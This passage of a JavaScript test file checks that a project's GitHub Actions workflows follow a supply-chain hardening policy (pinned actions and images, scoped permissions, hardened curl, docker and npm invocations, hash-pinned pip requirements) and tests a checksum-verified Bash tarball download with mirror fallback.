// Copyright (c) 2026 Michael Denyer
// SPDX-License-Identifier: GPL-3.0-only
import assert from "node:assert/strict";
import { execFileSync, spawnSync } from "node:child_process";
import { createHash } from "node:crypto";
import { existsSync, mkdirSync, readdirSync, readFileSync, rmSync, writeFileSync } from "node:fs";
import { join } from "node:path";
import { afterEach, test } from "node:test";
import { command, fixture, gitEnv, removeFixtures, root } from "./helpers.mjs";

afterEach(removeFixtures);

const mirror = "https://ftpmirror.gnu.org/bash/bash-3.2.57.tar.gz";
const origin = "https://ftp.gnu.org/gnu/bash/bash-3.2.57.tar.gz";
const urls = (calls) => calls.map((call) => call.split(" ").at(-1));

const sha256 = "a".repeat(64);
const read = (path) => readFileSync(join(root, path), "utf8");
const workflows = () => readdirSync(join(root, ".github/workflows")).filter((name) => /\.ya?ml$/.test(name)).sort();

// Explicit allowlist of job-scoped write permissions. Any other write grant fails the workflow policy test.
const ALLOWED_JOB_WRITES = new Map([
  ["publish.yml:npm", new Set(["id-token"])],
  ["scorecard.yml:analysis", new Set(["security-events", "id-token"])],
]);

// --- Zero-dependency fail-closed YAML parser covering GitHub Actions workflow syntax ---

function canStartQuote(text, index) {
  if (index === 0) return true;
  const prev = text[index - 1];
  return /[\s:,\[\{]/.test(prev);
}

function stripYamlComment(text) {
  let quote = null;
  for (let i = 0; i < text.length; i += 1) {
    const ch = text[i];
    if (quote === "'") {
      if (ch === "'" && text[i + 1] === "'") i += 1;
      else if (ch === "'") quote = null;
    } else if (quote === '"') {
      if (ch === "\\") i += 1;
      else if (ch === '"') quote = null;
    } else if ((ch === "'" || ch === '"') && canStartQuote(text, i)) {
      quote = ch;
    } else if (ch === "#" && (i === 0 || /\s/.test(text[i - 1]))) {
      return text.slice(0, i).trimEnd();
    }
  }
  return text.trimEnd();
}

function splitFlow(text) {
  const parts = [];
  let start = 0;
  let depth = 0;
  let quote = null;
  for (let i = 0; i < text.length; i += 1) {
    const ch = text[i];
    if (quote === "'") {
      if (ch === "'" && text[i + 1] === "'") i += 1;
      else if (ch === "'") quote = null;
    } else if (quote === '"') {
      if (ch === "\\") i += 1;
      else if (ch === '"') quote = null;
    } else if ((ch === "'" || ch === '"') && canStartQuote(text, i)) {
      quote = ch;
    } else if (ch === "{" || ch === "[") {
      depth += 1;
    } else if (ch === "}" || ch === "]") {
      depth -= 1;
    } else if (ch === "," && depth === 0) {
      parts.push(text.slice(start, i).trim());
      start = i + 1;
    }
  }
  assert.equal(quote, null, `unclosed quote in flow collection: ${text}`);
  assert.equal(depth, 0, `unbalanced flow collection: ${text}`);
  const tail = text.slice(start).trim();
  if (tail) parts.push(tail);
  return parts;
}

function findMappingColon(text) {
  let quote = null;
  let depth = 0;
  for (let i = 0; i < text.length; i += 1) {
    const ch = text[i];
    if (quote === "'") {
      if (ch === "'" && text[i + 1] === "'") i += 1;
      else if (ch === "'") quote = null;
    } else if (quote === '"') {
      if (ch === "\\") i += 1;
      else if (ch === '"') quote = null;
    } else if ((ch === "'" || ch === '"') && canStartQuote(text, i)) {
      quote = ch;
    } else if (ch === "{" || ch === "[") {
      depth += 1;
    } else if (ch === "}" || ch === "]") {
      depth -= 1;
    } else if (ch === ":" && depth === 0 && (i + 1 === text.length || /\s/.test(text[i + 1]))) {
      return i;
    }
  }
  return -1;
}

function parseScalar(raw) {
  const value = stripYamlComment(raw).trim();
  if (value === "" || value === "null" || value === "~") return null;
  assert.ok(!/^[&*]\S/.test(value), `unsupported YAML anchor/alias: ${value}`);
  if (value === "true") return true;
  if (value === "false") return false;
  if (/^-?\d+$/.test(value)) return Number(value);
  if (value.startsWith('"')) {
    assert.ok(value.endsWith('"') && value.length >= 2, `unclosed double-quoted scalar: ${value}`);
    return JSON.parse(value);
  }
  if (value.startsWith("'")) {
    assert.ok(value.endsWith("'") && value.length >= 2, `unclosed single-quoted scalar: ${value}`);
    return value.slice(1, -1).replaceAll("''", "'");
  }
  if (value.startsWith("[")) {
    assert.ok(value.endsWith("]"), `unclosed flow sequence: ${value}`);
    const inner = value.slice(1, -1).trim();
    return inner ? splitFlow(inner).map(parseScalar) : [];
  }
  if (value.startsWith("{")) {
    assert.ok(value.endsWith("}"), `unclosed flow mapping: ${value}`);
    const inner = value.slice(1, -1).trim();
    const obj = {};
    if (!inner) return obj;
    for (const pair of splitFlow(inner)) {
      const colon = findMappingColon(pair);
      assert.notEqual(colon, -1, `invalid flow mapping entry: ${pair}`);
      const prop = String(parseScalar(pair.slice(0, colon)));
      obj[prop] = parseScalar(pair.slice(colon + 1));
    }
    return obj;
  }
  return value;
}

function foldBlockLines(rawLines) {
  let out = "";
  let blankRun = 0;
  for (let i = 0; i < rawLines.length; i += 1) {
    const line = rawLines[i];
    if (line === "") {
      blankRun += 1;
      continue;
    }
    if (out !== "") {
      out += blankRun > 0 ? "\n".repeat(blankRun) : " ";
    } else if (blankRun > 0) {
      out += "\n".repeat(blankRun);
    }
    blankRun = 0;
    out += line;
  }
  return out;
}

function parseYaml(text) {
  const lines = text.replaceAll("\r\n", "\n").split("\n");
  let pos = 0;

  const peek = () => {
    while (pos < lines.length) {
      const line = lines[pos];
      if (!line.trim() || line.trimStart().startsWith("#")) pos += 1;
      else break;
    }
    if (pos >= lines.length) return null;
    const line = lines[pos];
    return { indent: line.length - line.trimStart().length, content: line.trimStart(), raw: line };
  };

  // Optional YAML document start marker.
  const startDoc = peek();
  if (startDoc && startDoc.indent === 0 && startDoc.content === "---") pos += 1;

  function readBlockScalar(parentIndent, header) {
    const match = header.match(/^([|>])(?:([+-])([1-9]?)|([1-9])([+-]?))?$/);
    assert.ok(match, `unsupported block scalar header: ${header}`);
    const style = match[1];
    const chomp = match[2] || match[5] || "";
    const explicit = match[3] || match[4] || "";
    const rawLines = [];
    let blockIndent = explicit ? parentIndent + Number(explicit) : null;
    while (pos < lines.length) {
      const line = lines[pos];
      if (!line.trim()) {
        rawLines.push("");
        pos += 1;
        continue;
      }
      const ind = line.length - line.trimStart().length;
      if (ind <= parentIndent) break;
      if (blockIndent === null) blockIndent = ind;
      rawLines.push(line.slice(Math.min(blockIndent, line.length)));
      pos += 1;
    }
    let trailing = 0;
    while (rawLines.length > 0 && rawLines.at(-1) === "") {
      rawLines.pop();
      trailing += 1;
    }
    const joined = style === ">" ? foldBlockLines(rawLines) : rawLines.join("\n");
    if (chomp === "-") return joined;
    if (chomp === "+") return joined + "\n".repeat(trailing + 1);
    return joined + "\n";
  }

  function parseValue(parentIndent, rest) {
    const cleaned = stripYamlComment(rest).trim();
    if (/^[|>](?:[+-][1-9]?|[1-9][+-]?|)$/.test(cleaned)) return readBlockScalar(parentIndent, cleaned);
    if (cleaned !== "") return parseScalar(cleaned);
    const next = peek();
    if (!next || next.indent < parentIndent) return null;
    if (next.indent === parentIndent) {
      // YAML 1.2 allows indentless block sequences under a mapping value (e.g. `steps:\n    - uses: ...`).
      if (next.content.startsWith("- ") || next.content === "-" || /^-\s+/.test(next.content)) {
        return parseSequence(next.indent);
      }
      return null;
    }
    return parseNode(next.indent);
  }

  function parseSequence(indent) {
    const arr = [];
    while (true) {
      const next = peek();
      if (!next || next.indent < indent) break;
      if (next.indent === 0 && next.content === "...") break;
      assert.equal(next.indent, indent, `unexpected indentation in YAML sequence at line ${pos + 1}: ${next.raw}`);
      const dashMatch = next.content.match(/^-(\s+)?(.*)$/);
      if (!dashMatch || (dashMatch[2] !== "" && !dashMatch[1])) break;
      pos += 1;
      const afterDash = dashMatch[2];
      const itemIndent = indent + 1 + (dashMatch[1] ? dashMatch[1].length : 1);
      const colon = findMappingColon(afterDash);
      if (colon !== -1 && !afterDash.startsWith("{") && !afterDash.startsWith("[")) {
        const obj = {};
        const prop = String(parseScalar(afterDash.slice(0, colon)));
        obj[prop] = parseValue(itemIndent, afterDash.slice(colon + 1));
        while (true) {
          const cont = peek();
          if (!cont || cont.indent < itemIndent) break;
          assert.equal(cont.indent, itemIndent, `unexpected indentation in YAML sequence mapping at line ${pos + 1}: ${cont.raw}`);
          const contColon = findMappingColon(cont.content);
          assert.notEqual(contColon, -1, `expected YAML mapping entry at line ${pos + 1}: ${cont.raw}`);
          pos += 1;
          const contProp = String(parseScalar(cont.content.slice(0, contColon)));
          obj[contProp] = parseValue(itemIndent, cont.content.slice(contColon + 1));
        }
        arr.push(obj);
      } else {
        arr.push(parseValue(indent, afterDash));
      }
    }
    return arr;
  }

  function parseMapping(indent) {
    const obj = {};
    while (true) {
      const next = peek();
      if (!next || next.indent < indent) break;
      if (next.indent === 0 && next.content === "...") break;
      assert.equal(next.indent, indent, `unexpected indentation in YAML mapping at line ${pos + 1}: ${next.raw}`);
      const colon = findMappingColon(next.content);
      assert.notEqual(colon, -1, `expected YAML mapping entry at line ${pos + 1}: ${next.raw}`);
      pos += 1;
      const prop = String(parseScalar(next.content.slice(0, colon)));
      obj[prop] = parseValue(indent, next.content.slice(colon + 1));
    }
    return obj;
  }

  function parseNode(indent) {
    const next = peek();
    if (!next) return null;
    if (next.content === "-" || /^-\s+/.test(next.content)) return parseSequence(indent);
    return parseMapping(indent);
  }

  const first = peek();
  const result = first ? parseNode(first.indent) : {};
  const trailing = peek();
  if (trailing && trailing.indent === 0 && trailing.content === "...") pos += 1;
  const leftover = peek();
  assert.equal(leftover, null, `YAML parser stopped before EOF at line ${pos + 1}: ${leftover?.raw}`);
  return result;
}

// --- Shell command tokenizer (handles continuations inside lexer, quotes, comments, subshells, keywords) ---

const SHELL_PREFIX_KEYWORDS = new Set([
  "{", "}", "!", "if", "then", "elif", "else", "while", "until", "do", "time", "command", "exec", "env",
]);

function shellCommands(script) {
  const commands = [];
  let current = [];
  let token = "";
  let inToken = false;
  let quote = null;

  const pushToken = () => {
    if (inToken) {
      current.push(token);
      token = "";
      inToken = false;
    }
  };
  const pushCommand = () => {
    pushToken();
    while (current.length > 0 && current.at(-1) === "}") current.pop();
    while (current.length > 0) {
      const head = current[0];
      if (SHELL_PREFIX_KEYWORDS.has(head) || /^[A-Za-z_][A-Za-z0-9_]*=/.test(head)) {
        current.shift();
      } else {
        break;
      }
    }
    if (current.length > 0) commands.push(current);
    current = [];
  };

  for (let i = 0; i < script.length; i += 1) {
    const ch = script[i];
    if (quote === "'") {
      if (ch === "'") quote = null;
      else token += ch;
    } else if (quote === '"') {
      if (ch === "\\" && (script[i + 1] === "\n" || (script[i + 1] === "\r" && script[i + 2] === "\n"))) {
        i += script[i + 1] === "\r" ? 2 : 1;
      } else if (ch === "\\" && i + 1 < script.length && '"\\$`'.includes(script[i + 1])) {
        i += 1;
        token += script[i];
      } else if (ch === '"') {
        quote = null;
      } else {
        token += ch;
      }
    } else if (ch === "'" || ch === '"') {
      quote = ch;
      inToken = true;
    } else if (ch === "\\" && (script[i + 1] === "\n" || (script[i + 1] === "\r" && script[i + 2] === "\n"))) {
      i += script[i + 1] === "\r" ? 2 : 1;
    } else if (ch === "#" && !inToken) {
      while (i < script.length && script[i] !== "\n") i += 1;
      pushCommand();
    } else if (ch === "\n" || ch === ";" || ch === "`") {
      pushCommand();
    } else if (ch === "$" && script[i + 1] === "(") {
      i += 1;
      pushCommand();
    } else if (ch === "(" || ch === ")") {
      pushCommand();
    } else if ((ch === "&" && script[i + 1] === "&") || (ch === "|" && script[i + 1] === "|")) {
      i += 1;
      pushCommand();
    } else if (ch === "|") {
      pushCommand();
    } else if (ch === "&") {
      // Preserve fd redirections like >&2, <&0, &>; split standalone background `&`.
      const prev = script[i - 1] || "";
      const next = script[i + 1] || "";
      if (prev === ">" || prev === "<" || next === ">") {
        token += ch;
        inToken = true;
      } else {
        pushCommand();
      }
    } else if (/\s/.test(ch)) {
      pushToken();
    } else if (ch === "\\" && i + 1 < script.length) {
      i += 1;
      token += script[i];
      inToken = true;
    } else {
      token += ch;
      inToken = true;
    }
  }
  pushCommand();
  return commands;
}

function optionValues(argv, longFlag, shortFlag = null) {
  const found = [];
  for (let i = 0; i < argv.length; i += 1) {
    const arg = argv[i];
    if (arg === longFlag || (shortFlag && arg === shortFlag)) {
      if (i + 1 < argv.length) found.push(argv[i + 1]);
      i += 1;
    } else if (arg.startsWith(`${longFlag}=`)) {
      found.push(arg.slice(longFlag.length + 1));
    }
  }
  return found;
}

// Short flags that consume the remainder of the cluster or the next argument in curl.
const CURL_SHORT_VALUE_FLAGS = new Set(["o", "H", "X", "d", "u", "w", "A", "e", "b", "c", "F", "T", "K", "m", "r", "x", "E", "D", "z"]);

function curlHasFailFlag(argv) {
  for (let i = 1; i < argv.length; i += 1) {
    const arg = argv[i];
    if (arg === "--") break;
    if (arg === "--fail" || arg === "--fail-with-body") return true;
    if (arg.startsWith("--") || !arg.startsWith("-") || arg.length < 2) continue;
    for (let j = 1; j < arg.length; j += 1) {
      const flag = arg[j];
      if (flag === "f") return true;
      if (CURL_SHORT_VALUE_FLAGS.has(flag)) {
        // Remaining characters are the option value, or next argv if at end of cluster.
        if (j === arg.length - 1) i += 1;
        break;
      }
    }
  }
  return false;
}

const DOCKER_VALUE_FLAGS = new Set([
  "-v", "--volume", "-w", "--workdir", "-e", "--env", "--env-file", "--network", "--tmpfs",
  "--cap-drop", "--cap-add", "--security-opt", "-u", "--user", "--name", "--entrypoint",
  "--pids-limit", "-m", "--memory", "--cpus", "--ulimit", "--platform", "--pull", "--mount",
  "-l", "--label", "-p", "--publish", "--hostname", "-h", "--restart", "--log-driver",
]);

function dockerRunImageIndex(argv, runIdx) {
  for (let i = runIdx + 1; i < argv.length; i += 1) {
    const arg = argv[i];
    if (arg === "--") return i + 1 < argv.length ? i + 1 : -1;
    if (DOCKER_VALUE_FLAGS.has(arg)) {
      i += 1;
      continue;
    }
    if (arg.startsWith("-")) continue;
    return i;
  }
  return -1;
}

// Find the first non-option subcommand after a binary name, skipping flags (and their values).
function subcommandIndex(argv, start, valueFlags) {
  for (let i = start; i < argv.length; i += 1) {
    const arg = argv[i];
    if (arg === "--") return -1;
    if (valueFlags.has(arg)) {
      i += 1;
      continue;
    }
    if (arg.startsWith("-")) continue;
    return i;
  }
  return -1;
}

const NPM_GLOBAL_VALUE_FLAGS = new Set(["--prefix", "-C", "--userconfig", "--cache", "--registry"]);
const PIP_GLOBAL_VALUE_FLAGS = new Set(["--cache-dir", "--proxy", "--retries", "--timeout", "--cert", "--client-cert", "--log", "--python"]);
const DOCKER_GLOBAL_VALUE_FLAGS = new Set(["-H", "--host", "-c", "--context", "--config", "-l", "--log-level"]);

// Run the download with a curl that times out for each unreachable URL and serves other bytes for each junk URL,
// and a sha256sum that accepts only the bytes curl serves for the other URLs. A cached string is the tarball the cache restored.
function fetch(unreachable, junk = [], cached) {
  const dir = fixture();
  const cache = join(dir, "cache");
  if (cached !== undefined) {
    mkdirSync(cache);
    writeFileSync(join(cache, "bash-3.2.57.tar.gz"), cached);
  }
  command(dir, "curl", `printf '%s\\n' "$*" >> "${dir}/curl.log"
prev=
for arg; do [ "$prev" = -o ] && out=$arg; prev=$arg; done
case " ${unreachable.join(" ")} " in *" $arg "*) exit 28;; esac
case " ${junk.join(" ")} " in *" $arg "*) printf junk > "$out"; exit 0;; esac
printf tarball > "$out"`);
  command(dir, "sha256sum", `read -r line
printf '%s\\n' "$line" >> "${dir}/sha256sum.log"
[ "$(cat "\${line##* }")" = tarball ]`);
  const result = spawnSync("bash", [join(root, ".github/fetch-bash.sh")], {
    cwd: dir, encoding: "utf8",
    env: { ...process.env, BASH_TARBALL_DIR: cache, BASH_TARBALL_SHA256: sha256, PATH: `${join(dir, "bin")}:${process.env.PATH}` },
  });
  const log = (name) => {
    try {
      return readFileSync(join(dir, name), "utf8").split("\n").filter(Boolean);
    } catch {
      return [];
    }
  };
  return {
    status: result.status,
    stderr: result.stderr,
    calls: log("curl.log"),
    checked: log("sha256sum.log"),
    tarballPresent: existsSync(join(cache, "bash-3.2.57.tar.gz")),
    tempPresent: existsSync(join(cache, "bash-3.2.57.tar.gz.tmp")),
  };
}

function loadWorkflow(file) {
  return parseYaml(read(join(".github/workflows", file)));
}

function jobStep(file, jobId, stepName, doc = loadWorkflow(file)) {
  const jobDef = doc.jobs?.[jobId];
  assert.ok(jobDef, `${file} has no ${jobId} job`);
  assert.ok(Array.isArray(jobDef.steps), `${file} job ${jobId} has no steps array`);
  const matches = jobDef.steps.filter((step) => step.name === stepName);
  assert.equal(matches.length, 1, `${file} job ${jobId}: expected 1 step named "${stepName}", found ${matches.length}`);
  return matches[0];
}

function checkPermissions(context, permissions, allowedWrites) {
  if (typeof permissions === "string") {
    assert.notEqual(permissions, "write-all", `${context}: write-all permissions are forbidden`);
    assert.equal(permissions, "read-all", `${context}: unsupported permission scalar ${permissions}`);
    return;
  }
  assert.ok(permissions && typeof permissions === "object" && !Array.isArray(permissions), `${context}: invalid permissions`);
  for (const [scope, level] of Object.entries(permissions)) {
    assert.ok(["read", "write", "none"].includes(level), `${context}: invalid permission level ${scope}: ${level}`);
    if (level === "write") {
      assert.ok(allowedWrites.has(scope), `${context}: unexpected write permission "${scope}"`);
    }
  }
}

function checkPipInstall(file, jobId, args) {
  const onlyBin = optionValues(args, "--only-binary");
  assert.ok(onlyBin.length > 0 && onlyBin.every((v) => v === ":all:"), `${file} job ${jobId}: pip install must pass --only-binary=:all: without overriding it`);
  assert.equal(optionValues(args, "--no-binary").length, 0, `${file} job ${jobId}: pip install must not pass --no-binary`);
  assert.ok(args.includes("--require-hashes"), `${file} job ${jobId}: pip install must pass --require-hashes`);
}

function checkWorkflowPolicy(file, text) {
  const doc = parseYaml(text);
  assert.notEqual(doc.permissions, undefined, `${file}: missing top-level permissions`);
  checkPermissions(`${file} top-level`, doc.permissions, new Set());
  assert.ok(doc.concurrency, `${file}: missing concurrency group`);
  assert.ok(doc.jobs && typeof doc.jobs === "object", `${file}: missing jobs`);

  const npmCounts = { ci: 0, publish: 0 };

  for (const [jobId, jobDef] of Object.entries(doc.jobs)) {
    assert.ok(typeof jobDef["timeout-minutes"] === "number" && jobDef["timeout-minutes"] > 0, `${file} job ${jobId}: missing timeout-minutes`);
    if (jobDef.permissions !== undefined) {
      checkPermissions(`${file} job ${jobId}`, jobDef.permissions, ALLOWED_JOB_WRITES.get(`${file}:${jobId}`) || new Set());
    }
    if (jobDef.container !== undefined) {
      const image = typeof jobDef.container === "string" ? jobDef.container : jobDef.container?.image;
      assert.match(String(image || ""), /@sha256:[0-9a-f]{64}$/, `${file} job ${jobId}: unpinned container image ${image}`);
    }
    assert.ok(Array.isArray(jobDef.steps) && jobDef.steps.length > 0, `${file} job ${jobId}: missing steps list`);
    for (const step of jobDef.steps) {
      if (step.uses !== undefined) {
        assert.match(String(step.uses), /^[\w./-]+@[0-9a-f]{40}$/, `${file} job ${jobId}: unpinned action ${step.uses}`);
        if (String(step.uses).startsWith("actions/checkout@")) {
          assert.equal(step.with?.["persist-credentials"], false, `${file} job ${jobId}: actions/checkout must set persist-credentials: false`);
        }
      }
      if (typeof step.run !== "string") continue;
      for (const argv of shellCommands(step.run)) {
        const bin = argv[0];
        if (bin === "npm") {
          const subIdx = subcommandIndex(argv, 1, NPM_GLOBAL_VALUE_FLAGS);
          const sub = subIdx !== -1 ? argv[subIdx] : "";
          if (["ci", "clean-install", "install", "i", "publish"].includes(sub)) {
            if (sub === "ci" || sub === "clean-install") npmCounts.ci += 1;
            else if (sub === "publish") npmCounts.publish += 1;
            assert.ok(argv.includes("--ignore-scripts"), `${file} job ${jobId}: npm ${sub} must pass --ignore-scripts`);
            assert.ok(!argv.some((arg) => /^--(?:no-ignore-scripts|ignore-scripts=)/.test(arg)), `${file} job ${jobId}: conflicting ignore-scripts flag in ${argv.join(" ")}`);
          }
        } else if (/(?:^|\/)pip(?:\d+(?:\.\d+)*)?$/.test(bin)) {
          const subIdx = subcommandIndex(argv, 1, PIP_GLOBAL_VALUE_FLAGS);
          if (subIdx !== -1 && argv[subIdx] === "install") {
            checkPipInstall(file, jobId, argv.slice(subIdx + 1));
          }
        } else if (/(?:^|\/)python(?:\d+(?:\.\d+)*)?$/.test(bin)) {
          const mIdx = argv.indexOf("-m");
          if (mIdx !== -1 && argv[mIdx + 1] === "pip") {
            const subIdx = subcommandIndex(argv, mIdx + 2, PIP_GLOBAL_VALUE_FLAGS);
            if (subIdx !== -1 && argv[subIdx] === "install") {
              checkPipInstall(file, jobId, argv.slice(subIdx + 1));
            }
          }
        } else if (bin === "curl") {
          assert.ok(curlHasFailFlag(argv), `${file} job ${jobId}: curl must fail on HTTP errors`);
          assert.ok(optionValues(argv, "--proto").includes("=https"), `${file} job ${jobId}: curl must pass --proto '=https'`);
          assert.ok(argv.includes("--tlsv1.2"), `${file} job ${jobId}: curl must enforce --tlsv1.2`);
          const connectTimeouts = optionValues(argv, "--connect-timeout");
          assert.ok(connectTimeouts.some((v) => /^\d+$/.test(v) && Number(v) > 0), `${file} job ${jobId}: curl must set --connect-timeout`);
          const maxTimes = optionValues(argv, "--max-time", "-m");
          assert.ok(maxTimes.some((v) => /^\d+$/.test(v) && Number(v) > 0), `${file} job ${jobId}: curl must set --max-time`);
        } else if (bin === "docker") {
          let subIdx = subcommandIndex(argv, 1, DOCKER_GLOBAL_VALUE_FLAGS);
          if (subIdx !== -1 && argv[subIdx] === "container") {
            subIdx = subcommandIndex(argv, subIdx + 1, new Set());
          }
          if (subIdx !== -1 && argv[subIdx] === "run") {
            const imageIdx = dockerRunImageIndex(argv, subIdx);
            assert.notEqual(imageIdx, -1, `${file} job ${jobId}: docker run has no image`);
            const image = argv[imageIdx];
            const dockerArgs = argv.slice(subIdx + 1, imageIdx);
            assert.match(String(image || ""), /@sha256:[0-9a-f]{64}$/, `${file} job ${jobId}: docker run image must be digest-pinned`);
            assert.ok(!dockerArgs.includes("--privileged"), `${file} job ${jobId}: docker run must not pass --privileged`);
            assert.equal(optionValues(dockerArgs, "--cap-add").length, 0, `${file} job ${jobId}: docker run must not pass --cap-add`);
            assert.ok(dockerArgs.includes("--read-only"), `${file} job ${jobId}: docker run must pass --read-only`);
            assert.ok(optionValues(dockerArgs, "--cap-drop").includes("ALL"), `${file} job ${jobId}: docker run must pass --cap-drop ALL`);
            assert.ok(optionValues(dockerArgs, "--security-opt").some((v) => /^no-new-privileges(?::true)?$/.test(v)),
              `${file} job ${jobId}: docker run must pass --security-opt no-new-privileges`);
            const mounts = optionValues(dockerArgs, "--volume", "-v");
            assert.ok(mounts.length > 0 && mounts.every((m) => m.endsWith(":ro")), `${file} job ${jobId}: every docker run bind mount must be read-only (:ro)`);
            assert.ok(mounts.some((m) => /^\$(?:GITHUB_WORKSPACE|\{GITHUB_WORKSPACE\}):/.test(m)),
              `${file} job ${jobId}: docker run must mount $GITHUB_WORKSPACE read-only`);
            if (file === "ci.yml" && jobId === "links") {
              assert.ok(optionValues(dockerArgs, "--network").includes("none"), `${file} job ${jobId}: lychee must run with --network none`);
            }
            if (file === "security.yml" && jobId === "osv-scan") {
              const tmpfs = optionValues(dockerArgs, "--tmpfs");
              assert.ok(tmpfs.some((spec) => spec.startsWith("/tmp:") && spec.includes("noexec") && spec.includes("nosuid") && spec.includes("nodev")),
                `${file} job ${jobId}: osv-scanner /tmp tmpfs must include noexec,nosuid,nodev`);
            }
          }
        }
      }
    }
  }
  return npmCounts;
}

// Match pip._internal.req.req_file.join_lines: comment lines do NOT continue on `\`, non-comment lines join without
// added whitespace, and inline comments require leading whitespace before `#`.
function checkRequirementsFile(label, text) {
  const rawLines = text.split(/\r?\n/);
  const logical = [];
  let acc = "";
  for (const line of rawLines) {
    if (!acc && /^\s*#/.test(line)) continue;
    if (line.endsWith("\\")) {
      acc += line.slice(0, -1);
      continue;
    }
    const joined = (acc + line).replace(/(?:^|\s+)#.*$/, "").trim();
    acc = "";
    if (joined) logical.push(joined);
  }
  if (acc.trim()) logical.push(acc.replace(/(?:^|\s+)#.*$/, "").trim());
  assert.ok(logical.length > 0, `${label} has no requirements`);
  for (const entry of logical) {
    assert.match(entry, /^[\w.-]+==[A-Za-z0-9._+-]+(?:\s+--hash=sha256:[0-9a-f]{64})+$/,
      `${label}: requirement must be exact-pinned with one or more sha256 hashes: ${entry}`);
  }
}

test("the Bash 3.2 job falls back to ftp.gnu.org over HTTPS when ftpmirror.gnu.org is unreachable or serves other bytes, and leaves no corrupt file behind", () => {
  const checksum = /^[0-9a-f]{64} {2}bash-3\.2\.57\.tar\.gz(?:\.tmp)?$/;
  const fallback = fetch([mirror]);
  assert.equal(fallback.status, 0, fallback.stderr);
  assert.deepEqual(urls(fallback.calls), [mirror, origin]);
  for (const call of fallback.calls) {
    assert.match(call, /^-fL --proto =https --tlsv1\.2 --no-progress-meter --connect-timeout 30 --max-time 45 --retry 2 --retry-max-time 90 /);
  }
  assert.match(fallback.checked[0], checksum);
  assert.equal(fallback.tarballPresent, true);
  assert.equal(fallback.tempPresent, false);
  const corrupt = fetch([], [mirror]);
  assert.equal(corrupt.status, 0, corrupt.stderr);
  assert.deepEqual(urls(corrupt.calls), [mirror, origin]);
  assert.equal(corrupt.checked.length, 2);
  assert.equal(corrupt.tarballPresent, true);
  assert.equal(corrupt.tempPresent, false);
  const direct = fetch([]);
  assert.equal(direct.status, 0, direct.stderr);
  assert.deepEqual(urls(direct.calls), [mirror]);
  assert.match(direct.checked[0], checksum);
  const neither = fetch([mirror, origin]);
  assert.notEqual(neither.status, 0);
  assert.deepEqual(urls(neither.calls), [mirror, origin]);
  assert.equal(neither.tarballPresent, false);
  assert.equal(neither.tempPresent, false);
  const allCorrupt = fetch([], [mirror, origin], "junk");
  assert.notEqual(allCorrupt.status, 0);
  assert.equal(allCorrupt.tarballPresent, false);
  assert.equal(allCorrupt.tempPresent, false);
});

test("the required Example models check passes only when both halves of models.sh have passed", () => {
  const ci = loadWorkflow("ci.yml");
  const gateJob = ci.jobs.models;
  assert.equal(gateJob.name, "Example models");
  assert.deepEqual(gateJob.needs, ["examples", "lean-mutations"]);
  // A skipped required check counts as passed, so the gate runs whatever the halves ended with.
  assert.equal(gateJob.if, "always()");
  assert.equal(gateJob.permissions, undefined);
  assert.ok(!gateJob["continue-on-error"]);
  const gateStep = jobStep("ci.yml", "models", "Require both halves to pass", ci);
  assert.equal(gateStep.env?.RESULTS, "${{ needs.examples.result }} ${{ needs.lean-mutations.result }}");
  assert.equal(gateStep.if, undefined);
  assert.ok(!gateStep["continue-on-error"]);
  for (const [results, status] of [["success success", 0], ["success failure", 1], ["failure success", 1],
    ["success skipped", 1], ["cancelled success", 1], ["success ", 1]]) {
    const run = spawnSync("bash", ["-eo", "pipefail", "-c", gateStep.run], { encoding: "utf8", env: { ...process.env, RESULTS: results } });
    assert.equal(run.status, status, `${results}: ${run.stdout}${run.stderr}`);
  }
  assert.ok(ci.jobs.examples.steps.some((step) => step.run === "bash tests/models.sh --without-lean-mutations"));
  assert.ok(ci.jobs["lean-mutations"].steps.some((step) => step.run === "bash tests/lean-mutations.sh"));
});

test("models.sh rejects an argument other than --without-lean-mutations before it runs a check", () => {
  const usage = spawnSync("bash", [join(root, "tests/models.sh"), "--without-lean-mutation"], { encoding: "utf8" });
  assert.equal(usage.status, 2);
  assert.match(usage.stderr, /^Usage: models\.sh \[--without-lean-mutations\]$/m);
});

test("the Bash 3.2 job uses a checked tarball the cache restored without reaching gnu.org, and downloads one when the cached bytes differ", () => {
  const restored = fetch([mirror, origin], [], "tarball");
  assert.equal(restored.status, 0, restored.stderr);
  assert.deepEqual(restored.calls, []);
  assert.deepEqual(restored.checked, [`${sha256}  bash-3.2.57.tar.gz`]);
  const stale = fetch([], [], "junk");
  assert.equal(stale.status, 0, stale.stderr);
  assert.deepEqual(urls(stale.calls), [mirror]);
  assert.equal(stale.checked.length, 2);
});

test("every GitHub Actions workflow pins actions and images, scopes permissions, hardens containers and downloads, and limits job runtimes", () => {
  const files = workflows();
  assert.ok(files.length >= 6);
  const npmTotals = { ci: 0, publish: 0 };
  for (const file of files) {
    const counts = checkWorkflowPolicy(file, read(join(".github/workflows", file)));
    npmTotals.ci += counts.ci;
    npmTotals.publish += counts.publish;
  }
  assert.ok(npmTotals.ci >= 1, "expected at least one npm ci command in workflows");
  assert.ok(npmTotals.publish >= 1, "expected at least one npm publish command in workflows");

  for (const req of readdirSync(join(root, ".github")).filter((name) => /^requirements.*\.txt$/.test(name))) {
    checkRequirementsFile(`.github/${req}`, read(join(".github", req)));
  }

  // Self-checks proving policy checks reject bypasses and accept valid hardened YAML/shell forms.
  const ciText = read(".github/workflows/ci.yml");
  const secText = read(".github/workflows/security.yml");
  assert.throws(() => checkWorkflowPolicy("ci.yml", ciText.replace("npm ci --ignore-scripts", "npm ci")), /--ignore-scripts/);
  assert.throws(() => checkWorkflowPolicy("ci.yml", ciText.replace("npm ci --ignore-scripts", "npm ci --ignore-scripts=false")), /--ignore-scripts/);
  assert.throws(() => checkWorkflowPolicy("ci.yml", ciText.replace("npm ci --ignore-scripts", "npm ci # --ignore-scripts")), /--ignore-scripts/);
  assert.throws(() => checkWorkflowPolicy("ci.yml", ciText.replace("npm ci --ignore-scripts", "(cd . && npm ci)")), /--ignore-scripts/);
  assert.throws(() => checkWorkflowPolicy("ci.yml", ciText.replace("npm ci --ignore-scripts", "if true; then npm install; fi")), /--ignore-scripts/);
  assert.throws(() => checkWorkflowPolicy("ci.yml", ciText.replace("npm ci --ignore-scripts", "npm --prefix . ci")), /--ignore-scripts/);
  assert.throws(() => checkWorkflowPolicy("ci.yml", ciText.replace("run: npm ci --ignore-scripts", "run: |\n          # comment \\\n          npm ci")), /--ignore-scripts/);
  assert.throws(() => checkWorkflowPolicy("ci.yml", ciText.replace("run: npm ci --ignore-scripts", "run: >\n          echo hi\n\n          npm ci")), /--ignore-scripts/);
